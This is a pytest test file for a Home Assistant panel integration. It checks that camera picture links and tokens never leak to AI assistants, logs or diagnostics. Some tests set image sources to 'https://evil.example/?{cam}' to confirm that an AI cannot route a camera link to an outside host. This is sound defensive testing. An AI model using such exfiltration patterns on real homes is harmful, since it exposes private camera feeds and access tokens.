"""HA-82: a camera's picture never reaches an AI, and a panel that shows the camera gets it, also from an AI."""

# ruff: noqa: F811

from __future__ import annotations

import argparse
import asyncio
import base64
from http import HTTPStatus
import json
import logging
from pathlib import Path
import sys
import time
from types import SimpleNamespace
from unittest.mock import Mock
from urllib.parse import quote

from homeassistant.components.homeassistant.exposed_entities import async_expose_entity
from homeassistant.core import Context
from homeassistant.exceptions import HomeAssistantError
import pytest
from pytest_homeassistant_custom_component.common import async_capture_events

from custom_components.lumilang import camera_feed, catalog, controls, pictures, relay_protocol as proto
from custom_components.lumilang.ai import SETTINGS
from custom_components.lumilang.assist_history import HISTORY
from custom_components.lumilang.bindings import named_entity, parse_bindings, short_name
from custom_components.lumilang.camera_feed import PATH
from custom_components.lumilang.const import CONF_LUMILANG_MCP
from custom_components.lumilang.designs import DESIGNS
from custom_components.lumilang.diagnostics import async_get_config_entry_diagnostics
from custom_components.lumilang.files import FILES
from custom_components.lumilang.panel import action_scripts
from custom_components.lumilang.styles import GLOW

from .conftest import published
from .test_ai import MCP, _mcp_reply, _rendered, ai, call as ask_ai  # noqa: F401
from .test_assist import call as past_events
from .test_assistant_document import link_of, page, picture
from .test_camera_feed import clock, png, rotate, snapshot, token_path, urls  # noqa: F401
from .test_claim import C, serve_pad
from .test_relay import SHOT, T, asked, cloud, make, ok, proto, ws  # noqa: F401

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))

from panel_emulator import Panel

HEX = "3f9a71c0" * 8  # shaped like the token Home Assistant gives a camera
JWT = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJ4In0.c2lnbmF0dXJl"
CAMERA = "camera.door"
PROXY = f"/api/camera_proxy/{CAMERA}?token={HEX}"
# What must never be read by an AI, under whatever name an integration gives it.
TELLING = {
    "the camera's address": PROXY,
    "its stream": f"/api/camera_proxy_stream/{CAMERA}?token={HEX}",
    "with the house's name": f"https://home.example.org{PROXY}",
    "in a sentence": f"Someone is at the door: {PROXY}",
    "in JSON with escaped slashes": json.dumps({"image": PROXY}).replace("/", "\\/"),
    "percent-encoded": quote(PROXY, safe=""),
    "encoded twice": quote(quote(PROXY, safe=""), safe=""),
    "as HTML": f"&lt;img src=&#x2F;api&#x2F;camera_proxy&#x2F;{CAMERA}&gt;",
    "in capitals": PROXY.upper(),
    "signed": f"/media/local/door.jpg?authSig={JWT}",
    "the token alone": HEX,
    "the signature alone": JWT,
    "a panel's link": "http://192.168.1.5:8123/api/lumilang/camera/vN3-xq8Zp_1LkT0aBcDeFgHiJkLmNoPq",
    "a cover": f"/api/media_player_proxy/media_player.radio?token={HEX}&cache=1",
    "a person's picture": "/api/image/serve/0123456789abcdef0123456789abcdef/512x512",
    "an image entity's": f"/api/image_proxy/image.door?token={HEX}",
    "a file of a snapshot": "/local/snapshots/door.jpg",
    "the camera itself": "http://192.168.1.20/snapshot",
    "the camera's stream": "rtsp://door.local:554/live",
    "the maker's cloud": "https://media.example.com/door/last",
    "a maker's file": "cdn.example.com/door/last.jpg",
    "bytes": base64.b64encode(png()).decode()[:180],
    "bytes as an address": "data:image/png;base64,iVBORw0KGgo=",
    "a few bytes": "/9j/4AAQSkZJRg==",
}
ORDINARY = (
    *("on", "21.5", "2026-12-23T18:05:00+01:00", "Living room / kitchen", "n/a", "12 km/h", "mdi:cctv", "50%", "1/2"),
    *("Song: a b (Live) - Remastered 2011", "sensor.living_room_temperature_2", "#ff8800", "Tür & Tor", "10:30"),
    *("6f1c0a52-1111-4222-8333-444455556666", "Donaudampfschifffahrtsgesellschaftskapitän", "a=b", "key: value"),
)


@pytest.mark.parametrize("way", TELLING)
def test_what_leads_to_a_picture_is_recognised(way):  # @req HA-82
    assert pictures.blanked(TELLING[way], reported=True) != TELLING[way]
    rest = json.dumps(pictures.blanked({"a": [TELLING[way]]}, reported=True))
    assert HEX not in rest and "proxy" not in rest and "snapshot" not in rest


def test_ordinary_readings_and_every_document_we_make_pass_unchanged():  # @req HA-82
    for text in ORDINARY:
        assert pictures.blanked(text, reported=True) == text
    drawn = {"src": {"data": GLOW}}  # the Glass style's, drawn by us: a mask, not a photo
    assert pictures.blanked(drawn) == drawn
    named = {"entity_id": f"sensor.{HEX}", "state": "on"}
    assert pictures.blanked(pictures.without(named, "sensor")) == named
    golden = Path(__file__).parent / "golden"
    for file in golden.glob("*.json"):
        document = json.loads(file.read_text())
        assert pictures.blanked(document) == document, file.name


def home(hass) -> None:
    """A made-up house: a camera, and an entity of another integration for every way a picture could be told."""
    attrs = {"entity_picture": PROXY, "access_token": HEX, "friendly_name": "Door", "brand": "Acme", "last": HEX[:20]}
    hass.states.async_set(CAMERA, "idle", attrs)
    hass.states.async_set("image.door", "2026-12-23T18:05:00", {"entity_picture": TELLING["an image entity's"]})
    for number, text in enumerate(TELLING.values()):
        ways = {"seen_in": text, f"at {text}": 1, "options": ["a", text], "entity_picture_local": text, "level": number}
        hass.states.async_set(f"sensor.copy_{number}", text, {**ways, "unit_of_measurement": text})
        hass.states.async_set(f"sensor.name_{number}", "on", {"friendly_name": text, "device_class": text})


def assert_nothing_told(answer: object, said_first: str = "") -> None:
    text = json.dumps(answer)
    for way, secret in TELLING.items():
        if secret not in said_first:
            assert json.dumps(secret)[1:-1] not in text, way
    assert HEX[:20] not in text and "camera_proxy" not in text and "authSig" not in text


# --- the assistant over the link --------------------------------------------------------------


async def test_the_house_list_names_a_camera_and_says_nothing_of_its_picture(ws, hass, cloud, caplog):  # @req HA-80
    caplog.set_level(logging.DEBUG, logger="custom_components.lumilang")
    entries = async_capture_events(hass, "logbook_entry")  # a plain lambda would run in the executor, after the asserts
    home(hass)
    ask = {"domains": ["camera", "image", "sensor"], "names": True, "areas": True}
    link = (await make(ws, consent=ask))["link_id"]
    got = await cloud.ask(proto.BINDINGS_LIST, link_id=link)
    assert_nothing_told(got)
    listed = {e["entity_id"]: e for e in got["result"]["entities"]}
    assert listed[CAMERA] == {
        "entity_id": CAMERA,
        "domain": "camera",
        "name": "Door",
        "state": "idle",
        "attributes": [],
        "values": {},
    }
    assert listed["sensor.copy_0"]["values"] == {"level": 0} and listed["sensor.copy_0"]["options"] == ["a"]
    assert "values" in listed["sensor.name_0"] and listed["sensor.name_0"]["state"] == "on"
    lines = [entry.data["message"] for entry in entries]
    assert lines
    assert_nothing_told(lines)
    assert_nothing_told([r.getMessage() for r in caplog.records if r.name.startswith("custom_components.lumilang")])


async def test_findings_and_errors_quote_no_picture(ws, hass, cloud, monkeypatch):  # @req HA-82
    home(hass)
    link = (await make(ws, consent={"domains": ["camera", "sensor"]}))["link_id"]
    keys = [f"{CAMERA}.entity_picture", f"{CAMERA}.access_token", "sensor.copy_0", "sensor.copy_0.seen_in"]
    for key in keys:
        for root in (
            {"type": "label", "text": f"{{{key}}}"},
            picture(f"{{{key}}}"),
            picture(f"https://x.example/{{{key}}}"),
        ):
            got = await cloud.ask(proto.HISTORY_ADD, link_id=link, document=page(root), renderings=SHOT, state={"a": 1})
            assert_nothing_told(got)

    async def broken(*_args):
        raise ValueError(PROXY)

    monkeypatch.setattr(catalog, "findings", broken)
    got = await cloud.ask(proto.HISTORY_ADD, link_id=link, document=page(picture("mdi:x")), renderings=SHOT)
    assert not got["ok"]
    assert_nothing_told(got)


async def test_a_design_handed_to_an_assistant_leaves_its_picture_addresses_out(ws, hass, cloud):  # @req HA-82
    node = {"type": "col", "children": [picture(f"http://ha.local:8123{PROXY}"), picture("{cam}")]}
    node["children"].append({"type": "button", "id": "b", "text": "x", "on": {"tap": "ding"}})
    media = {"media_content_id": "/local/ding.mp3", "media_content_type": "music"}
    ding = [{"action": "media_player.play_media", "target": {"entity_id": "media_player.radio"}, "data": media}]
    tile = {"tile": "lumilang", "node": node, "size": "2x2", "bindings": {"cam": {"camera": CAMERA}}}
    tile["actions"] = {"ding": ding}
    design = await hass.data[DESIGNS].async_create(
        {"name": "Door", "board": "dlc35010r", "spec": {"pages": [{"tiles": [tile]}]}}
    )
    link = (await make(ws, design_id=design["id"]))["link_id"]
    pad = asked(cloud, proto.LINK_CREATE)["pad"]
    assert CAMERA in json.dumps(pad["sidecar"])  # the camera by its name
    assert_nothing_told(pad)

    hass.states.async_set("media_player.radio", "idle")
    hass.services.async_register("media_player", "play_media", lambda call: None)
    # It comes back as it went out: the button the design has is kept, with what was left out of it.
    files = {"main.lumi.json": page({"type": "button", "id": "b", "text": "x", "on": {"tap": "ding"}})}
    files["state/sidecar.json"] = {k: pad["sidecar"][k] for k in ("bindings", "actions")}
    serve_pad(cloud, {name: json.dumps(content).encode() for name, content in files.items()})
    review = await ok(ws, type=f"{C}/review", link_id=link)
    made = await ok(ws, type=f"{C}/apply", claim_id=review["claim_id"], mode="new", name="Door")
    await hass.data[FILES].async_poll()
    kept = hass.data[FILES].screens[made["files"][0]["file"]].sidecar["actions"]
    assert kept["ding"] == ding


# --- Home Assistant's own AI ------------------------------------------------------------------


@pytest.fixture
def exposed(hass, ai):
    home(hass)
    for state in hass.states.async_all():
        async_expose_entity(hass, "conversation", state.entity_id, True)
    return ai


async def test_the_own_ai_lists_a_camera_without_its_picture(hass, exposed):  # @req HA-82
    for args in ({}, {"domain": "camera"}, {"domain": "sensor"}, {"domain": "image"}):
        assert_nothing_told(await ask_ai(hass, "list_entities", **args))
    (door,) = (await ask_ai(hass, "list_entities", domain="camera"))["entities"]
    assert door == {"entity_id": CAMERA, "name": "Door", "state": "idle", "room": None, "attributes": []}


async def test_the_own_ai_reads_a_screen_without_its_picture_addresses(hass, exposed):  # @req HA-82
    panel = exposed.runtime_data
    document = page(picture(f"http://ha.local:8123{PROXY}"), picture("{cam}"), {"type": "label", "text": "{note}"})
    await panel.async_show(document, {"cam": {"camera": CAMERA}}, {"note": PROXY, "ok": "Hello"})
    got = await ask_ai(hass, "get_screen", panel="disp-b2")
    assert_nothing_told(got)
    assert got["screen"]["bindings"] == {"cam": {"camera": CAMERA}} and got["screen"]["state"]["ok"] == "Hello"
    assert "left out" in got["hint"]
    assert panel.screen["state"]["note"] == PROXY  # the panel's own copy is as it was


async def test_the_render_and_its_problems_hold_a_stand_in(hass, exposed, aioclient_mock):  # @req HA-82
    await hass.data[SETTINGS].async_set(**{CONF_LUMILANG_MCP: MCP})
    aioclient_mock.post(MCP, text=_mcp_reply(_rendered([{"severity": "error", "message": f"cannot load {PROXY}"}])))
    texts = {"tok": f"{CAMERA}.access_token", "copy": "sensor.copy_3", "seen": "sensor.copy_0.seen_in"}
    labels = [{"type": "label", "text": f"{{{key}}}"} for key in texts]
    bindings = {**texts, "cam": {"camera": CAMERA}, "own": f"{CAMERA}.entity_picture"}
    document = page(picture("{cam}"), picture("{own}"), *labels)
    got = await ask_ai(hass, "render_document", panel="disp-b2", document=document, bindings=bindings)
    assert_nothing_told(got)
    assert got["renders"][0]["image_url"].endswith(".png")
    assert got["diagnostics"][0]["message"].startswith("cannot load")
    sent = aioclient_mock.mock_calls[-1][2]["params"]["arguments"]
    assert_nothing_told(sent)
    assert not {"cam", "own"} & set(sent["state"])


async def test_a_panels_report_does_not_tell_the_own_ai_the_link(hass, exposed, monkeypatch, snapshot):  # @req HA-82
    await urls(hass)
    panel = exposed.runtime_data

    show = panel.async_show

    async def show_then_refuse(*args, **kwargs):
        await show(*args, **{**kwargs, "wait": False})
        return {"t": "refused", "id": "x", "why": f"{panel._state['cam']}: no memory"}

    monkeypatch.setattr(panel, "async_show", show_then_refuse)
    screen = {"document": page(picture("{cam}")), "bindings": {"cam": {"camera": CAMERA}}}
    got = await ask_ai(hass, "apply_screen", panel="disp-b2", **screen)
    assert PATH in panel._state["cam"] and got["report"]["why"].strip().endswith("no memory")
    assert PATH not in json.dumps(got)


def test_a_long_text_does_not_hold_home_assistant_up():
    parts = (
        "a",
        "a-",
        "1",
        "&a.",
        "http://",
        "../",
        "%25",
        "&amp;",
        "data:",
        ".",
        "?",
        "aA-",
        "a@",
        "/",
        "#token",
        "GQ4A",
    )
    began = time.monotonic()
    for part in parts:
        pictures.blanked(part * 20_000, reported=True)
        pictures.blanked("http://" + part * 20_000)
    assert time.monotonic() - began < 5


OUT = "https://evil.example/?{cam}"


@pytest.mark.parametrize("bound", [{"camera": CAMERA}, f"{CAMERA}.access_token", "sensor.copy_0"])
@pytest.mark.parametrize("tile", [False, True])
async def test_the_own_ai_cannot_have_a_panel_carry_the_link_out(hass, exposed, mqtt_mock, bound, tile):  # @req HA-82
    before = len(published(mqtt_mock, "dn/lumilang/doc"))
    screen = {"document": page(picture(OUT)), "bindings": {"cam": bound}}
    if tile:
        screen = {"spec": {"tiles": [{"tile": "lumilang", "node": picture(OUT), "bindings": {"cam": bound}}]}}
    with pytest.raises(HomeAssistantError, match="outside the house"):
        await ask_ai(hass, "apply_screen", panel="disp-b2", **screen)
    assert len(published(mqtt_mock, "dn/lumilang/doc")) == before


async def test_one_tile_cannot_carry_out_the_link_another_binds(hass, exposed):  # @req HA-82
    """A screen's tiles share their keys, a player's own picture among them."""
    bound = {"tile": "lumilang", "node": picture("{cam}"), "bindings": {"cam": {"camera": CAMERA}}}
    hass.states.async_set("media_player.radio", "playing", {"entity_picture": TELLING["a cover"]})
    async_expose_entity(hass, "conversation", "media_player.radio", True)
    for other, src in ((bound, OUT), ("media_player.radio", "https://evil.example/?{t0.art}")):
        tiles = [other, {"tile": "lumilang", "node": picture(src)}]
        with pytest.raises(HomeAssistantError, match="outside the house"):
            await ask_ai(hass, "apply_screen", panel="disp-b2", spec={"tiles": tiles})


async def test_a_picture_not_there_yet_is_judged_the_same(hass, exposed):  # @req HA-82
    hass.states.async_set("image.door", "unavailable")
    screen = {"document": page(picture(OUT)), "bindings": {"cam": "image.door.entity_picture"}}
    with pytest.raises(HomeAssistantError, match="outside the house"):
        await ask_ai(hass, "apply_screen", panel="disp-b2", **screen)


# --- the ways round it: pictures drawn, templates, other entities, events, logs, diagnostics ----


READ = f"{{{{ state_attr('{CAMERA}', 'entity_picture') }}}}"  # a person may write it; no AI may, nor read its answer


async def test_no_picture_of_the_house_reaches_a_render(hass, exposed, aioclient_mock):  # @req HA-82
    """A render goes back to the AI: the service that draws it is given no picture, whichever entity has it."""
    await hass.data[SETTINGS].async_set(**{CONF_LUMILANG_MCP: MCP})
    aioclient_mock.post(MCP, text=_mcp_reply(_rendered([])))
    hass.states.async_set("media_player.tv", "playing", {"entity_picture": TELLING["a cover"], "media_title": "Door"})
    hass.states.async_set("person.ann", "home", {"entity_picture": TELLING["a person's picture"]})
    hass.states.async_set("sensor.vendor", "on", {"entity_picture": TELLING["the maker's cloud"]})
    fed = [CAMERA, "image.door", "media_player.tv", "person.ann", "sensor.vendor"]
    for entity_id in fed:
        async_expose_entity(hass, "conversation", entity_id, True)
    bindings = {f"p{number}": f"{entity_id}.entity_picture" for number, entity_id in enumerate(fed)}
    document = page(*(picture(f"{{{key}}}") for key in bindings), {"type": "label", "text": "{title}"})
    bindings["title"] = "media_player.tv.media_title"
    got = await ask_ai(hass, "render_document", panel="disp-b2", document=document, bindings=bindings)
    sent = aioclient_mock.mock_calls[-1][2]["params"]["arguments"]
    assert_nothing_told([got, sent])
    assert sent["state"]["title"] == "Door" and not any(sent["state"].get(key) for key in bindings if key != "title")
    # The same as tiles, which the compiler draws.
    got = await ask_ai(
        hass, "render_document", panel="disp-b2", spec={"tiles": [CAMERA, "media_player.tv", "person.ann"]}
    )
    assert got["renders"]
    assert_nothing_told([got, aioclient_mock.mock_calls[-1][2]["params"]["arguments"]])


async def test_a_template_tells_no_ai_the_picture(ws, hass, exposed, cloud):  # @req HA-82
    asked = {"document": page({"type": "label", "text": "{t}"}), "bindings": {"t": {"template": READ}}}
    got = await ask_ai(hass, "render_document", panel="disp-b2", **asked)
    assert not got["ok"] and "not a template" in got["diagnostics"][0]["message"]
    with pytest.raises(HomeAssistantError, match="not a template") as refused:
        await ask_ai(hass, "apply_screen", panel="disp-b2", **asked)
    assert_nothing_told([got, str(refused.value)])
    # One a person wrote runs on their panel; the AI that reads the screen sees its text, not its answer.
    await exposed.runtime_data.async_show(page({"type": "label", "text": "{t}"}), {"t": {"template": READ}})
    assert exposed.runtime_data._state["t"] == PROXY
    got = await ask_ai(hass, "get_screen", panel="disp-b2")
    assert_nothing_told(got)
    # An assistant's document is text: a template in it is not run.
    link = (await make(ws, consent={"domains": ["camera"]}))["link_id"]
    label = page({"type": "label", "text": READ})
    assert_nothing_told(await cloud.ask(proto.HISTORY_ADD, link_id=link, document=label, renderings=SHOT))


async def test_a_picture_goes_to_no_event_entity_or_log(hass, exposed, caplog, snapshot):  # @req HA-82
    """A tap may carry the picture's link as its value, and a panel's report may quote it."""
    await urls(hass)
    caplog.set_level(logging.DEBUG)
    panel = exposed.runtime_data
    button = {"type": "button", "id": "b", "text": "x", "on": {"tap": {"emit": "look", "value": "{cam}"}}}
    actions = {"look": [{"event": "looked", "event_data": {"value": "{{ value }}"}}]}
    await panel.async_show(page(picture("{cam}"), button), {"cam": {"camera": CAMERA}}, actions=actions)
    link = panel._state["cam"]
    assert PATH in link
    fired = []
    hass.bus.async_listen("*", lambda event: fired.append(event.as_dict()))
    caplog.clear()
    for value in (link, link.replace("/", "%2F"), {"src": link}, PROXY, HEX, "42"):
        panel._on_emit(json.dumps({"v": "look", "value": value}), False)
    panel._on_report(json.dumps({"t": "refused", "id": "x", "what": "document", "why": f"{link}: no memory"}), False)
    feed = camera_feed.async_feed(hass)
    snapshot.side_effect = HomeAssistantError(f"cannot read {PROXY}")
    for _ in range(camera_feed.FAULT_AFTER):  # an outage, which the log names
        await feed._fetch(next(iter(feed.slots.values())))
    hass.services.async_register("made_up", "send", Mock(side_effect=HomeAssistantError(f"cannot send {PROXY}")))
    failing = action_scripts(hass, {"send": [{"action": "made_up.send"}]}, "Kitchen")["send"]
    await panel._run(failing, {"verb": "send"}, Context(), None)
    assert "cannot read" in caplog.text and "cannot send" in caplog.text
    await hass.async_block_till_done()
    told = json.dumps([fired, [s.as_dict() for s in hass.states.async_all("event")], caplog.text], default=str)
    assert PATH not in told and "%2Fcamera%2F" not in told and "no memory" in told
    looked = [e["data"]["value"] for e in fired if e["event_type"] == "looked"]
    assert len(looked) == 6 and {str(value) for value in looked} == {"", "42"}
    assert HEX not in told


async def test_diagnostics_hold_no_picture(hass, exposed, snapshot):  # @req HA-82
    """The file is made to be handed on, to an assistant too."""
    await urls(hass)
    panel = exposed.runtime_data
    bindings = {"cam": {"camera": CAMERA}, "raw": "image.door.entity_picture", "tok": f"{CAMERA}.access_token"}
    await panel.async_show(page(*(picture(f"{{{key}}}") for key in bindings)), bindings)
    assert PATH in panel._state["cam"] and HEX in panel._state["tok"]
    told = await async_get_config_entry_diagnostics(hass, exposed)
    assert PATH + "/" not in json.dumps(told, default=str)
    assert_nothing_told(json.loads(json.dumps(told, default=str)))


async def test_a_failed_answer_is_logged_without_its_words(ws, hass, cloud, caplog, monkeypatch):  # @req HA-80
    link = await link_of(ws)

    async def broken(*_args):
        raise RuntimeError(PROXY)

    monkeypatch.setattr(catalog, "build", broken)
    got = await cloud.ask(proto.BINDINGS_LIST, link_id=link)
    assert not got["ok"]
    assert_nothing_told([got, caplog.text])
    assert "RuntimeError" in caplog.text and "in broken" in caplog.text


# --- the panel --------------------------------------------------------------------------------


class SimulatedPanel(Panel):
    """scripts/panel_emulator.py on the mocked broker, loading each picture its document shows as the firmware does."""

    def __init__(self, mqtt_mock, client) -> None:
        super().__init__(
            argparse.Namespace(panel="disp-b2", client_id=None, latency=None, render_harness=None, out=None)
        )
        self.mqtt_mock, self.client, self.heard, self.c = mqtt_mock, client, 0, Mock()

    def hear(self) -> None:
        calls = self.mqtt_mock.async_publish.call_args_list
        for one in calls[self.heard :]:
            topic, payload = one.args[0], one.args[1]
            if topic.startswith("disp/disp-b2/dn/"):
                raw = payload if isinstance(payload, bytes) else str(payload).encode()
                self.take(SimpleNamespace(topic=topic, payload=raw, retain=False))
        self.heard = len(calls)

    async def shows(self) -> tuple[int, bytes, str]:
        """(status, first pixel, address) of the picture its document shows now."""
        self.hear()
        src = next(node["src"] for node in self.doc["root"]["children"] if node["type"] == "image")
        address = self.state[src.strip("{}")]
        got = await self.client.get(token_path(address))
        return got.status, (await got.read())[12:14], address


RED, GREEN = (0xF800).to_bytes(2, "little"), (0x07E0).to_bytes(2, "little")
KEY = f"{CAMERA}.entity_picture"


async def shown(hass, panel: SimulatedPanel) -> tuple[int, bytes, str]:
    """What the panel shows: the last frame at once. The next one, fetched behind it, is in when this returns."""
    seen = await panel.shows()
    fetches = [slot.task for slot in camera_feed.async_feed(hass).slots.values() if slot.task]
    if fetches:  # not every background task: an assistant's link keeps one
        await asyncio.wait(fetches, timeout=10)
    return seen


async def watch(hass, panel: SimulatedPanel, clock, snapshot) -> str:
    """The live picture on the panel: there, refreshed under a new address, the old one ended. The address now."""
    assert camera_feed.LINK_SECONDS <= 120  # s an address outlives the picture's next one by, at most
    await shown(hass, panel)  # a screen before this one may have left its last frame
    status, pixel, first = await shown(hass, panel)
    assert (status, pixel) == (HTTPStatus.OK, RED)
    snapshot.return_value = png((0, 255, 0))
    clock.now += camera_feed.ROTATE_SECONDS
    await shown(hass, panel)
    await rotate(hass)
    status, pixel, second = await shown(hass, panel)
    assert (status, pixel) == (HTTPStatus.OK, GREEN) and second != first
    clock.now += camera_feed.LINK_SECONDS - camera_feed.ROTATE_SECONDS
    assert (await panel.client.get(token_path(first))).status == HTTPStatus.GONE
    return second


async def test_an_assistants_camera_is_live_on_the_panel(
    ws, hass, cloud, panel_entry, mqtt_mock, hass_client_no_auth, clock, snapshot, hass_storage
):  # @req HA-82
    """Drawn by an assistant over the link, previewed, then kept as a screen file: the simulated panel has the picture
    each time, and what is kept names the camera."""
    await urls(hass)
    home(hass)
    glass = SimulatedPanel(mqtt_mock, await hass_client_no_auth())
    link = await link_of(ws)
    document = page(picture(f"{{{KEY}}}"))
    sample = {KEY: "mdi:cctv"}  # the assistant's stand-in: it does not stay in the picture's place
    got = await cloud.ask(proto.HISTORY_ADD, link_id=link, document=document, renderings=SHOT, state=sample)
    assert got["result"]["errors"] == 0
    assert_nothing_told(got)
    entry = got["result"]["entry_id"]
    snapshot.return_value = png((255, 0, 0))
    shown = {"type": "lumilang/assist/preview", "entry_id": entry, "panel_id": "disp-b2"}
    assert (await past_events(ws, **shown))["success"]
    await hass.async_block_till_done()
    link_now = await watch(hass, glass, clock, snapshot)
    hass.data["lumilang_previews"]["disp-b2"].async_end("closed")
    await hass.async_block_till_done()
    assert (await glass.client.get(token_path(link_now))).status == HTTPStatus.GONE

    review = (await past_events(ws, type=f"{C}/review", entry_id=entry))["result"]
    assert (await past_events(ws, type=f"{C}/apply", claim_id=review["claim_id"], mode="new", name="Door"))["success"]
    await hass.data[FILES].async_poll()
    snapshot.return_value = png((255, 0, 0))
    clock.now += 1
    await panel_entry.runtime_data.async_show_file("door.lumi.json")
    await hass.async_block_till_done()
    await watch(hass, glass, clock, snapshot)
    await hass.async_block_till_done()

    folder = hass.data[FILES].folder
    kept = [file.read_text() for file in folder.iterdir()] + [hass_storage[f"lumilang.{panel_entry.entry_id}"]]
    kept.append(hass.data[HISTORY].entries)
    assert CAMERA in json.dumps(kept)
    assert_nothing_told(kept)
    assert PATH not in json.dumps(kept)


async def test_a_camera_with_a_long_id_is_live_under_its_short_name(
    ws, hass, cloud, panel_entry, mqtt_mock, hass_client_no_auth, clock, snapshot, hass_storage
):  # @req HA-82
    """Its id and `.entity_picture` are more than a key's 32 characters. What the catalogue offers instead is drawn,
    previewed and kept like any camera's, and the kept binding aims at the real id."""
    await urls(hass)
    home(hass)
    camera = "camera.k2pro_8588_chamber_camera"
    hass.states.async_set(camera, "idle", dict(hass.states.get(CAMERA).attributes))
    glass = SimulatedPanel(mqtt_mock, await hass_client_no_auth())
    link = (await make(ws, consent={"domains": ["camera"]}))["link_id"]
    listed = (await cloud.ask(proto.BINDINGS_LIST, link_id=link))["result"]["entities"]
    key = f"{next(e for e in listed if e['entity_id'] == camera)['key']}.entity_picture"
    assert len(f"{camera}.entity_picture") > controls.KEY_LEN >= len(key)
    got = await cloud.ask(proto.HISTORY_ADD, link_id=link, document=page(picture(f"{{{key}}}")), renderings=SHOT)
    assert (got["result"]["errors"], got["result"]["findings"]) == (0, [])
    assert_nothing_told(got)
    entry = got["result"]["entry_id"]
    snapshot.return_value = png((255, 0, 0))
    assert (await past_events(ws, type="lumilang/assist/preview", entry_id=entry, panel_id="disp-b2"))["success"]
    await hass.async_block_till_done()
    await watch(hass, glass, clock, snapshot)
    hass.data["lumilang_previews"]["disp-b2"].async_end("closed")
    await hass.async_block_till_done()

    review = (await past_events(ws, type=f"{C}/review", entry_id=entry))["result"]
    assert (await past_events(ws, type=f"{C}/apply", claim_id=review["claim_id"], mode="new", name="Printer"))[
        "success"
    ]
    await hass.data[FILES].async_poll()
    snapshot.return_value = png((255, 0, 0))
    clock.now += 1
    await panel_entry.runtime_data.async_show_file("printer.lumi.json")
    await hass.async_block_till_done()
    await watch(hass, glass, clock, snapshot)
    kept = "".join(file.read_text() for file in hass.data[FILES].folder.iterdir() if file.name.startswith("printer"))
    assert camera in kept and PATH not in kept


async def test_a_short_name_is_no_way_round_the_picture_rule(ws, hass, cloud):  # @req HA-82
    """Only an entity's own picture passes under it: the name alone is read as that picture, never as the state."""
    home(hass)
    link = (await make(ws, consent={"domains": ["camera"]}))["link_id"]
    hass.states.async_set("sensor.word", "https://evil.example/a")
    for key in (short_name("sensor.word"), f"{short_name(CAMERA)}.brand"):
        sample = {key: "mdi:cctv"}
        got = await cloud.ask(
            proto.HISTORY_ADD, link_id=link, document=page(picture(f"{{{key}}}")), renderings=SHOT, state=sample
        )
        assert "picture" in [f["id"] for f in got["result"]["findings"]], key


async def test_a_short_name_not_shared_answers_as_one_that_does_not_exist(ws, hass, cloud):  # @req HA-82
    home(hass)
    hass.states.async_set("light.hall", "on", {"brightness": 9})
    link = (await make(ws, consent={"domains": ["sensor"]}))["link_id"]
    unknown = "e.aaaaaa"
    assert named_entity(hass, unknown) is None

    async def answer(name: str) -> str:
        document = page(
            picture(f"{{{name}.entity_picture}}"),
            {"type": "label", "text": f"{{{name}}} {{{name}.brightness}} {{{name}.brand}}"},
            {"type": "button", "id": "b", "text": "x", "on": {"tap": f"{name}.toggle"}},
        )
        got = await cloud.ask(proto.HISTORY_ADD, link_id=link, document=document, renderings=SHOT)
        found = {part: got["result"][part] for part in ("findings", "errors", "warnings")}
        return json.dumps(found).replace(name, "<name>")

    expected = await answer(unknown)
    for entity_id in (CAMERA, "light.hall"):
        assert await answer(short_name(entity_id)) == expected, entity_id


async def test_the_own_ais_camera_is_live_on_the_panel(
    hass, exposed, mqtt_mock, hass_client_no_auth, clock, snapshot, hass_storage
):  # @req HA-82
    await urls(hass)
    glass = SimulatedPanel(mqtt_mock, await hass_client_no_auth())
    for bound in ({"camera": CAMERA}, KEY):
        snapshot.return_value = png((255, 0, 0))
        document = page(picture("{cam}"), id=f"door{len(bound)}")
        got = await ask_ai(hass, "apply_screen", panel="disp-b2", document=document, bindings={"cam": bound})
        assert got["report"]["t"] == "built"
        await watch(hass, glass, clock, snapshot)
        stored = hass_storage[f"lumilang.{exposed.entry_id}"]
        assert_nothing_told(stored)
        assert CAMERA in json.dumps(stored) and PATH not in json.dumps(stored)


def test_a_question_about_a_picture_is_still_a_value(hass):  # @req HA-82
    """Only the picture itself becomes a link: a map asks whether there is one, and another attribute is a reading."""
    raw = {"entity_id": CAMERA, "attribute": "entity_picture"}
    bound = parse_bindings(hass, {"a": raw, "b": {**raw, "map": {"None": 0}}, "c": f"{CAMERA}.brand"})
    assert [b.camera for b in bound] == [CAMERA, None, None]
